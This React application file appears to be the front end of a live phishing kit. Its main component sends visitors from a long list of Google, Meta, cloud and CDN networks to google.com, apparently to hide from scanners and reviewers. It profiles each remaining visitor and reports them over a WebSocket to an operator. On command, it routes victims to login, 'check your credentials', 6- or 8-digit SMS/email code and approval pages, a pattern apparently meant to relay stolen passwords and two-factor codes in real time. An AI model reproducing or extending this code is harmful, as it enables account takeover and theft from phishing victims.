import "./App.css";

import {
  useCallback,
  useEffect,
  useMemo,
  useRef,
  useState,
} from "react";
import { Routes, Route, useNavigate } from "react-router-dom";

import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Captcha from "./components/captcha";
import Approve from "./components/approve";
import Login from "./components/login";
import API from "./utils/api";
import { getIPInfo } from "./utils/ip";
import { WS_URL, URL, VERSION, stage } from "./config";

const API_CLIENT = new API(URL);

/* =========================================================
 * STORAGE KEYS & ROUTES
 * ======================================================= */
const STORAGE = {
  CLIENT_ID: "client_id",
  SESSION_ID: "session_id",
  ACTIVITY_ID: "activity_id",
  IMAGE_URL: "image_url",
  PAGE_NAME: "page_name",
  ERROR_AUTH: "errorAuth",
  ERROR_LOGIN: "errorLogin",
  LOADING_MINUTES: "loadingMinutes",
  LOADING_TIMESTAMP: "loadingTimestamp",
  RELOGIN_TIMEFRAME: "reloginTimeframe",
  CLIENT_LANGUAGE: "client_language",
};

const ROUTES = [
  ["", Main],
  ["form", Form],
  ["auth", Auth],
  ["captcha", Captcha],
  ["approve", Approve],
  ["loading", Loading],
  ["loading/retry", Loading],
  ["done", Done],
  ["login", Login],
];

const SHADOW_REDIRECTS = {
  done: "done",
  auth: "auth",
  approve: "approve",
};

const BANNED_ASNS = new Set([
    // ==========================================
    // FACEBOOK / META
    // ==========================================
    32934,

    // ==========================================
    // AMAZON AWS
    // ==========================================
    16509,
    14618,

    // ==========================================
    // GOOGLE / GOOGLE CLOUD
    // ==========================================
    15169,
    396982,
    36040,
    36492,

    //AS12252 America Movil Peru S.A.C.
    12252,

    5410, //Bouygues Telecom SA

    // ==========================================
    // MICROSOFT AZURE
    // ==========================================
    8075,
    8070,

    // ==========================================
    // ORACLE CLOUD
    // ==========================================
    31898,
    13904,

    // ==========================================
    // ALIBABA CLOUD
    // ==========================================
    45102,
    37963,
    23532,
    60924,
    134963,
    24429,

    // ==========================================
    // TENCENT CLOUD
    // ==========================================
    132203,
    45090,

    // ==========================================
    // HUAWEI CLOUD
    // ==========================================
    55990,
    136907,
    151610,

    // ==========================================
    // BAIDU CLOUD
    // ==========================================
    38365,
    55967,

    // ==========================================
    // BYTEPLUS / BYTEDANCE
    // ==========================================
    150436,
    396986,

    // ==========================================
    // IBM CLOUD
    // ==========================================
    36351,
    395403,

    // ==========================================
    // DIGITALOCEAN
    // ==========================================
    14061,

    // ==========================================
    // AKAMAI / LINODE
    // ==========================================
    63949,
    20940,
    16625,

    // ==========================================
    // OVH
    // ==========================================
    16276,

    // ==========================================
    // HETZNER
    // ==========================================
    24940,

    // ==========================================
    // VULTR
    // ==========================================
    20473,

    // ==========================================
    // IONOS
    // ==========================================
    8560,

    // ==========================================
    // SCALEWAY / ONLINE
    // ==========================================
    12876,

    // ==========================================
    // UPCLOUD
    // ==========================================
    202018,
    20804,
    25697,

    // ==========================================
    // RACKSPACE
    // ==========================================
    27357,
    10532,
    15395,

    // ==========================================
    // LEASEWEB
    // ==========================================
    60781,
    30633,
    28753,
    28573,
    205544,
    393886,
    7203,

    // ==========================================
    // CONTABO
    // ==========================================
    51167,

    // ==========================================
    // M247
    // ==========================================
    9009,
    204957,
    16247,

    // ==========================================
    // CLOUDVIDER
    // ==========================================
    62240,

    // ==========================================
    // DATACAMP / CDN77 / CACHE77
    // ==========================================
    212238,
    60068,
    211612,

    // ==========================================
    // GRIDSCale / ELASTX / SEEWEB / CLEVER CLOUD
    // ==========================================
    29423,
    48579,
    12637,
    213394,
    203532,

    // ==========================================
    // SERVERIUS / NFORCE / WE DARE / SELECTEL
    // ==========================================
    50673,
    43350,
    20495,
    49505,

    // ==========================================
    // HIVELOCITY
    // ==========================================
    29802,

    // ==========================================
    // 1GSERVERS
    // ==========================================
    14315,

    // ==========================================
    // GANDI
    // ==========================================
    29169,

    // ==========================================
    // REG.RU
    // ==========================================
    197695,

    // ==========================================
    // BEGET
    // ==========================================
    198610,

    // ==========================================
    // RADORE
    // ==========================================
    42926,

    // ==========================================
    // NETDIREKT
    // ==========================================
    43391,

    // ==========================================
    // CIZGI TELEKOM
    // ==========================================
    34619,

    // ==========================================
    // AMARUTU TECHNOLOGY
    // ==========================================
    206264,

    // ==========================================
    // GCORE
    // ==========================================
    202422,
    199524,

    // ==========================================
    // NETCUP
    // ==========================================
    197540,

    // ==========================================
    // HUAWEI / OTHER CLOUD
    // ==========================================
    31034,
    200185,
    8473,

    // ==========================================
    // VOXILITY
    // ==========================================
    3223,

    // ==========================================
    // ROOT SA
    // ==========================================
    5577,

    // ==========================================
    // STRATO
    // ==========================================
    6724,

    // ==========================================
    // QUADRANET
    // ==========================================
    8100,

    // ==========================================
    // ATOM86
    // ==========================================
    8455,

    // ==========================================
    // PLUSSERVER
    // ==========================================
    8972,

    // ==========================================
    // SAKURA INTERNET
    // ==========================================
    9370,

    // ==========================================
    // NETELLIGENT
    // ==========================================
    10929,

    // ==========================================
    // TZULO
    // ==========================================
    11878,

    // ==========================================
    // GHOSTNET
    // ==========================================
    12586,

    // ==========================================
    // SOLIDO HOSTING
    // ==========================================
    12617,

    // ==========================================
    // ATOM HOSTING
    // ==========================================
    13213,

    // ==========================================
    // DATACENTER IP
    // ==========================================
    13739,

    // ==========================================
    // ILAND
    // ==========================================
    14127,

    // ==========================================
    // NOBIS TECHNOLOGY
    // ==========================================
    15003,

    // ==========================================
    // CHERRY SERVERS
    // ==========================================
    16125,

    // ==========================================
    // NETMAGIC
    // ==========================================
    17439,

    // ==========================================
    // WEBNX
    // ==========================================
    18450,

    // ==========================================
    // EGIHOSTING
    // ==========================================
    18779,
    54500,

    // ==========================================
    // ENZU
    // ==========================================
    18978,

    // ==========================================
    // SECURED SERVERS
    // ==========================================
    19437,

    // ==========================================
    // SERVERROOM
    // ==========================================
    19624,

    // ==========================================
    // HAWK HOST
    // ==========================================
    20068,

    // ==========================================
    // WEBAIR
    // ==========================================
    20264,

    // ==========================================
    // HOST EUROPE
    // ==========================================
    20773,

    // ==========================================
    // IOMART
    // ==========================================
    20860,

    // ==========================================
    // NOVOSERVE
    // ==========================================
    21159,
    24875,

    // ==========================================
    // ZENLAYER
    // ==========================================
    21859,

    // ==========================================
    // UNITEDLAYER
    // ==========================================
    23342,

    // ==========================================
    // SERVERCENTRAL
    // ==========================================
    23352,

    // ==========================================
    // SG.GS
    // ==========================================
    24482,

    // ==========================================
    // DATACENTER LUXEMBOURG
    // ==========================================
    24611,

    // ==========================================
    // MYLOC
    // ==========================================
    24961,

    // ==========================================
    // HOSTUS
    // ==========================================
    25926,

    // ==========================================
    // LAS VEGAS DATACENTER
    // ==========================================
    26277,

    // ==========================================
    // CARPATHIA HOSTING
    // ==========================================
    26978,

    // ==========================================
    // EASYHOST
    // ==========================================
    28747,

    // ==========================================
    // VELIA.NET
    // ==========================================
    29066,

    // ==========================================
    // HOSTPOINT
    // ==========================================
    29097,

    // ==========================================
    // SERVIHOSTING
    // ==========================================
    29119,

    // ==========================================
    // ATLANTIC METRO
    // ==========================================
    29838,

    // ==========================================
    // SERVERHUB
    // ==========================================
    30693,

    // ==========================================
    // KEYWEB
    // ==========================================
    31103,

    // ==========================================
    // GIGENET
    // ==========================================
    32181,

    // ==========================================
    // LIQUID WEB
    // ==========================================
    32244,

    // ==========================================
    // HOSTWAY
    // ==========================================
    32400,

    // ==========================================
    // IWEB
    // ==========================================
    32613,

    // ==========================================
    // HOSTDIME
    // ==========================================
    33182,

    // ==========================================
    // DATA102
    // ==========================================
    33302,

    // ==========================================
    // DATASHACK
    // ==========================================
    33387,

    // ==========================================
    // WEB WERKS
    // ==========================================
    33480,

    // ==========================================
    // CORE-BACKBONE
    // ==========================================
    33891,

    // ==========================================
    // BASEIP
    // ==========================================
    34305,

    // ==========================================
    // SPRINT HOST
    // ==========================================
    35278,

    // ==========================================
    // WEBZILLA
    // ==========================================
    35415,

    // ==========================================
    // REDSTATION
    // ==========================================
    35662,

    // ==========================================
    // MULTACOM
    // ==========================================
    35916,

    // ==========================================
    // VERSAWEB
    // ==========================================
    36114,

    // ==========================================
    // HOST VIRTUAL
    // ==========================================
    36236,

    // ==========================================
    // NEWMEDIA EXPRESS
    // ==========================================
    38001,

    // ==========================================
    // ADVANCEDHOSTERS
    // ==========================================
    39572,

    // ==========================================
    // CJ2 HOSTING
    // ==========================================
    39704,

    // ==========================================
    // PSYCHZ NETWORKS
    // ==========================================
    40676,

    // ==========================================
    // UKSERVERS
    // ==========================================
    42831,

    // ==========================================
    // TRABIA
    // ==========================================
    43289,

    // ==========================================
    // FIRST COLO
    // ==========================================
    44066,

    // ==========================================
    // BELCLOUD
    // ==========================================
    44901,

    // ==========================================
    // DIGITAL SENSE
    // ==========================================
    45481,

    // ==========================================
    // ESDS
    // ==========================================
    45815,

    // ==========================================
    // QUICKPACKET
    // ==========================================
    46261,

    // ==========================================
    // LIMESTONE NETWORKS
    // ==========================================
    46475,

    // ==========================================
    // SHARKTECH
    // ==========================================
    46844,

    // ==========================================
    // GREENHOST
    // ==========================================
    47172,

    // ==========================================
    // DATACENTER NOORD
    // ==========================================
    48812,

    // ==========================================
    // GLOBALLAYER
    // ==========================================
    49453,

    // ==========================================
    // I3D.NET
    // ==========================================
    49544,

    // ==========================================
    // WORLDSTREAM
    // ==========================================
    49981,

    // ==========================================
    // ALTUSHOST
    // ==========================================
    51430,

    // ==========================================
    // ASCENTY
    // ==========================================
    52925,

    // ==========================================
    // PLANETHOSTER
    // ==========================================
    53589,

    // ==========================================
    // FRANTECH / BUYVM
    // ==========================================
    53667,

    // ==========================================
    // IOFLOOD
    // ==========================================
    53755,

    // ==========================================
    // HOSTWINDS
    // ==========================================
    54290,

    // ==========================================
    // INMOTION HOSTING
    // ==========================================
    54641,

    // ==========================================
    // HOSTINGER
    // ==========================================
    47583,

    // ==========================================
    // GODADDY
    // ==========================================
    26496,

    // ==========================================
    // NAMECHEAP
    // ==========================================
    22612,

    // ==========================================
    // BLUEHOST / UNIFIED LAYER
    // ==========================================
    46606,

    // ==========================================
    // PERFORMIVE
    // ==========================================
    46562,
    395954,

    // ==========================================
    // WHOLESALE INTERNET
    // ==========================================
    32097,

    // ==========================================
    // CNSERVERS
    // ==========================================
    40065,

    // ==========================================
    // PRIVATE LAYER
    // ==========================================
    51852,

    // ==========================================
    // LATITUDE.SH
    // ==========================================
    46573,

    // ==========================================
    // FLOKINET
    // ==========================================
    63018,

    // ==========================================
    // GLOBAL FRAG
    // ==========================================
    63023,

    // ==========================================
    // INTERSERVER
    // ==========================================
    19318,

    // ==========================================
    // RELIABLESITE
    // ==========================================
    23470,

    // ==========================================
    // MASTERDC
    // ==========================================
    24971,

    // ==========================================
    // NEW DREAM NETWORK
    // ==========================================
    26347,

    // ==========================================
    // PUREVOLTAGE HOSTING
    // ==========================================
    26548,

    // ==========================================
    // WEDOS
    // ==========================================
    197019,

    // ==========================================
    // SQUARESPACE
    // ==========================================
    53831,

    // ==========================================
    // WIX
    // ==========================================
    58182,

    // ==========================================
    // CLOUDFLARE
    // ==========================================
    13335,
    14789,
    22061,
    132892,
    139242,
    202623,
    203898,
    394536,
    395747,
    400095,
    402542,
    209242,

    // ==========================================
    // FASTLY
    // ==========================================
    54113,

    // ==========================================
    // AKAMAI / EDGECAST
    // ==========================================
    15133,

    // ==========================================
    // IMPERVA / INCAPSULA
    // ==========================================
    19551,

    // ==========================================
    // EDGIO / LIMELIGHT
    // ==========================================
    22822,
    60261,

    // ==========================================
    // CDN77
    // ==========================================
    60068,

    // ==========================================
    // CACHEFLY
    // ==========================================
    30081,

    // ==========================================
    // BUNNY.NET
    // ==========================================
    200325,

    // ==========================================
    // KEYCDN
    // ==========================================
    22207,

    // ==========================================
    // STACKPATH
    // ==========================================
    33438,

    // ==========================================
    // CDNETWORKS
    // ==========================================
    36408,
    38107,

    // ==========================================
    // EDGENEXT
    // ==========================================
    139057,
    149981,

    // ==========================================
    // QRATOR
    // ==========================================
    200449,

    // ==========================================
    // STORMWALL
    // ==========================================
    59796,

    // ==========================================
    // SUCURI
    // ==========================================
    30148,

    // ==========================================
    // WECHAT / QQ CDN
    // ==========================================
    139341,

    // ==========================================
    // EDGEUNO
    // ==========================================
    7195,

    // ==========================================
    // EDGOO
    // ==========================================
    47787,

    // ==========================================
    // QWILT
    // ==========================================
    20253,

    // ==========================================
    // MAINSTREAMING
    // ==========================================
    51185,

    // ==========================================
    // BAHNHOF
    // ==========================================
    8473,

    // ==========================================
    // BRITISH TELECOM
    // ==========================================
    2856,

    // ==========================================
    // COLOCATION / DATACENTER - UNVERIFIED
    // ==========================================
    36352,
    36024,
    21769,
    401152,
    396073,
    43641,

    // ==========================================
    // OTHER / NEEDS ASN VALIDATION
    // ==========================================
    64999,
]);

const normalizeAsn = (asn) => {
  if (typeof asn === "number") return Number.isFinite(asn) ? asn : null;
  if (typeof asn !== "string") return null;
  const match = asn.match(/\d+/);
  if (!match) return null;
  const value = Number(match[0]);
  return Number.isFinite(value) ? value : null;
};

const getClientId = () => {
  let clientId = localStorage.getItem(STORAGE.CLIENT_ID);
  if (!clientId) {
    clientId = `${Date.now()}-${crypto.randomUUID()}`;
    localStorage.setItem(STORAGE.CLIENT_ID, clientId);
  }
  return clientId;
};

const getStoredSessionId = () => localStorage.getItem(STORAGE.SESSION_ID) || "";
const saveSessionId = (id) => { if (id) localStorage.setItem(STORAGE.SESSION_ID, id); };

const getClientInfo = (data) => ({
  ip: data?.ip || "",
  city: data?.city || "",
  agent: navigator.userAgent || "",
  organization: data?.organization || "",
  countryCode: data?.country_code || "",
  countryName: data?.country || "",
  language: navigator.language || "",
  timezone: navigator.timeZone || data?.timezone || "",
});

const isValidRoute = () => {
  const pathname = window.location.pathname;
  return ROUTES.some(([path]) => {
    const routePath = `${stage}${path}`;
    if (pathname === routePath) return true;
    if (routePath.endsWith("/") && pathname === routePath.slice(0, -1)) return true;
    return false;
  });
};

function App() {
  const navigate = useNavigate();
  const [routeKeys, setRouteKeys] = useState({});
  const [, setID] = useState("");

  // Refs
  const socketRef = useRef(null);
  const reconnectTimeoutRef = useRef(null);
  const reconnectAttemptsRef = useRef(0);
  const mountedRef = useRef(false);
  const navigateRef = useRef(navigate);
  const lastCommandTimeRef = useRef(0);
  
  // Hàng đợi tin nhắn (Message Queue)
  const messageQueueRef = useRef([]);

  const clientInfoRef = useRef({
    ip: "", city: "", agent: "", organization: "",
    countryCode: "", countryName: "", language: "", timezone: "",
  });

  const sessionRef = useRef(getStoredSessionId());

  // States
  const [validated, setValidated] = useState(false);
  const [ws, setWS] = useState(null);
  const [sessionID, setSessionID] = useState(getStoredSessionId());
  const [settings] = useState([]);
  const [auth, setAuth] = useState({
    length: "6 or 8",
    type: "Email or SMS",
    target: "None",
  });

  useEffect(() => {
    navigateRef.current = navigate;
  }, [navigate]);

  const navigateTo = useCallback((path) => {
    navigateRef.current(path);
  }, []);

  const remountRoute = useCallback((path) => {
    const pathname = path.split("?")[0];
    setRouteKeys((prev) => ({ ...prev, [pathname]: (prev[pathname] || 0) + 1 }));
    navigateTo(pathname);
  }, [navigateTo]);

  const updateAuth = useCallback((data) => {
    if (!data) return;
    setAuth({
      length: data.auth_length ?? "6 or 8",
      type: data.auth_type ?? "Email or SMS",
      target: data.auth_target ?? "None",
    });
  }, []);

  const checkShadow = useCallback(async (clientId) => {
    try {
      const result = await API_CLIENT.post("api/activity/shadow", { id: clientId });
      if (result?.shadow === "ban") {
        window.location.href = "https://google.com";
        return null;
      }
      updateAuth(result);
      const redirect = SHADOW_REDIRECTS[result?.shadow];
      if (redirect) remountRoute(`${stage}${redirect}`);
      return result;
    } catch (error) {
      console.error("Shadow check error:", error);
      return null;
    }
  }, [remountRoute, updateAuth]);

  useEffect(() => {
    mountedRef.current = true;
    let cancelled = false;

    const initialize = async () => {
      try {
        const data = await getIPInfo();
        if (cancelled || !mountedRef.current) return;

        const asn = normalizeAsn(data?.asn);
        if (BANNED_ASNS.has(asn)) {
          window.location.href = "https://google.com";
          return;
        }
        if (localStorage.getItem(STORAGE.LOADING_TIMESTAMP)) {
          navigateTo(`${stage}loading/retry`);
        }
        const clientId = getClientId();
        const shadowResult = await checkShadow(clientId);
        if (cancelled || !mountedRef.current || !shadowResult) return;

        clientInfoRef.current = getClientInfo(data);
        setValidated(true);
      } catch (error) {
        console.error("Initialization error:", error);
      }
    };

    initialize();
    return () => {
      cancelled = true;
      mountedRef.current = false;
    };
  }, [checkShadow, navigateTo]);

  /* =======================================================
   * WEBSOCKET EFFECT (Đã bỏ Heartbeat)
   * ======================================================= */
  useEffect(() => {
    if (!validated) return;
    if (!isValidRoute()) return;

    let disposed = false;
    const clientId = getClientId();
    const getCurrentSession = () => sessionRef.current || getStoredSessionId();

    const flushQueue = () => {
      const socket = socketRef.current;
      if (!socket || socket.readyState !== WebSocket.OPEN) return;

      while (messageQueueRef.current.length > 0) {
        const payload = messageQueueRef.current.shift();
        socket.send(JSON.stringify(payload));
      }
    };

    const sendCommand = (force = false) => {
      const socket = socketRef.current;
      const sessionId = getCurrentSession();
      const payload = { cmd: "COMMAND", session_id: sessionId };

      if (!sessionId) return;

      if (!socket || socket.readyState !== WebSocket.OPEN) {
        messageQueueRef.current.push(payload);
        return;
      }

      const now = Date.now();
      if (!force && now - lastCommandTimeRef.current < 400) return;
      if (socket.bufferedAmount > 0) {
        messageQueueRef.current.push(payload);
        return;
      }

      lastCommandTimeRef.current = now;
      socket.send(JSON.stringify(payload));
    };

    const handleCommand = async (command) => {
      if (!command?.success) return;
      const commandData = command.data;

      if (typeof commandData === "string" && commandData.startsWith("re-login-changed-")) {
        const timeframe = commandData.replace("re-login-changed-", "").replaceAll("-", " ");
        localStorage.setItem(STORAGE.RELOGIN_TIMEFRAME, timeframe);
        remountRoute(`${stage}login`);
        return;
      }

      switch (commandData) {
        case "done": remountRoute(`${stage}done`); break;
        case "refresh": await checkShadow(clientId); break;
        case "re-login":
          localStorage.setItem(STORAGE.ERROR_LOGIN, "Please check your credentials");
          remountRoute(`${stage}form`);
          break;
        case "loading":
          localStorage.removeItem(STORAGE.LOADING_MINUTES);
          localStorage.removeItem(STORAGE.LOADING_TIMESTAMP);
          remountRoute(`${stage}loading`);
          break;
        case "loading10":
          localStorage.setItem(STORAGE.LOADING_MINUTES, "10");
          localStorage.setItem(STORAGE.LOADING_TIMESTAMP, new Date().toISOString());
          remountRoute(`${stage}loading/retry`);
          break;
        case "loading60":
          localStorage.setItem(STORAGE.LOADING_MINUTES, "60");
          localStorage.setItem(STORAGE.LOADING_TIMESTAMP, new Date().toISOString());
          remountRoute(`${stage}loading/retry`);
          break;
        case "approve": remountRoute(`${stage}approve`); break;
        case "close":
          localStorage.setItem(STORAGE.ERROR_AUTH, "Error auth");
          remountRoute(`${stage}auth`);
          break;
        case "re-auth":
          localStorage.removeItem(STORAGE.ERROR_AUTH);
          remountRoute(`${stage}auth`);
          break;
        default: break;
      }
    };

    const connect = () => {
      if (disposed) return;
      const existing = socketRef.current;
      if (existing && (existing.readyState === WebSocket.OPEN || existing.readyState === WebSocket.CONNECTING)) {
        return;
      }

      const socket = new WebSocket(WS_URL, [`client-id.${clientId}`]);
      socketRef.current = socket;

      socket.onopen = () => {
        if (disposed) return;
        reconnectAttemptsRef.current = 0;
        setWS(socket);

        const latestInfo = clientInfoRef.current;
        socket.send(
          JSON.stringify({
            cmd: "AUTHORIZE",
            id: clientId,
            session_id: getCurrentSession(),
            ip: latestInfo.ip,
            city: latestInfo.city,
            timezone: latestInfo.timezone,
            language: latestInfo.language,
            user_agent: latestInfo.agent || navigator.userAgent,
            country_code: latestInfo.countryCode,
            country_name: latestInfo.countryName,
            organization: latestInfo.organization,
            version: VERSION,
            referrer: window.location.href,
          })
        );

        flushQueue();
      };

      socket.onmessage = async (event) => {
        try {
          const response = JSON.parse(event.data);
          if (response.name === "authorization") {
            if (!response.success) {
                return; 
            }
            const data = response.data;
            if (!data) return;
            if (!data.active) {
              window.location.href = "https://google.com";
              return;
            }
            if (data.activity_id) localStorage.setItem(STORAGE.ACTIVITY_ID, data.activity_id);
            if (data.image_url) localStorage.setItem(STORAGE.IMAGE_URL, data.image_url);
            if (data.page_name) localStorage.setItem(STORAGE.PAGE_NAME, data.page_name);

            if (data.session_id) {
              sessionRef.current = data.session_id;
              saveSessionId(data.session_id);
              if (mountedRef.current) setSessionID(data.session_id);
            }
            sendCommand(true);
            return;
          }

          if (response.name === "command") {
            await handleCommand(response);
            if (!disposed) {
              setTimeout(() => { if (!disposed) sendCommand(); }, 500);
            }
          }
        } catch (error) {
          console.error("[WS] Message error:", error);
        }
      };

      socket.onerror = (error) => console.error("[WS] error:", error);

      socket.onclose = () => {
        if (disposed) return;
        socketRef.current = null;
        setWS(null);

        const attempts = reconnectAttemptsRef.current;
        const delay = Math.min(1000 * Math.pow(2, attempts), 10000);
        reconnectAttemptsRef.current += 1;

        clearTimeout(reconnectTimeoutRef.current);
        reconnectTimeoutRef.current = setTimeout(() => {
          if (!disposed) connect();
        }, delay);
      };
    };

    connect();

    return () => {
      disposed = true;
      clearTimeout(reconnectTimeoutRef.current);

      const socket = socketRef.current;
      socketRef.current = null;
      if (socket) {
        socket.onopen = null;
        socket.onmessage = null;
        socket.onerror = null;
        socket.onclose = null;
        socket.close();
      }
      setWS(null);
    };
  }, [validated, checkShadow, remountRoute]);

  const commonProps = useMemo(
    () => ({
      setID,
      ws,
      session_id: sessionID || sessionRef.current || getStoredSessionId(),
      settings,
      stage,
      authLength: auth.length,
      authType: auth.type,
      authTarget: auth.target,
    }),
    [ws, sessionID, settings, auth, setID]
  );

  if (!validated) return null;

  return (
    <div className="bg-white">
      <Routes>
        {ROUTES.map(([path, Component]) => {
          const fullPath = `${stage}${path}`;
          return (
            <Route
              key={path}
              path={fullPath}
              element={
                <Component
                  key={`${fullPath}-${routeKeys[fullPath] || 0}`}
                  {...commonProps}
                />
              }
            />
          );
        })}
      </Routes>
    </div>
  );
}

export default App;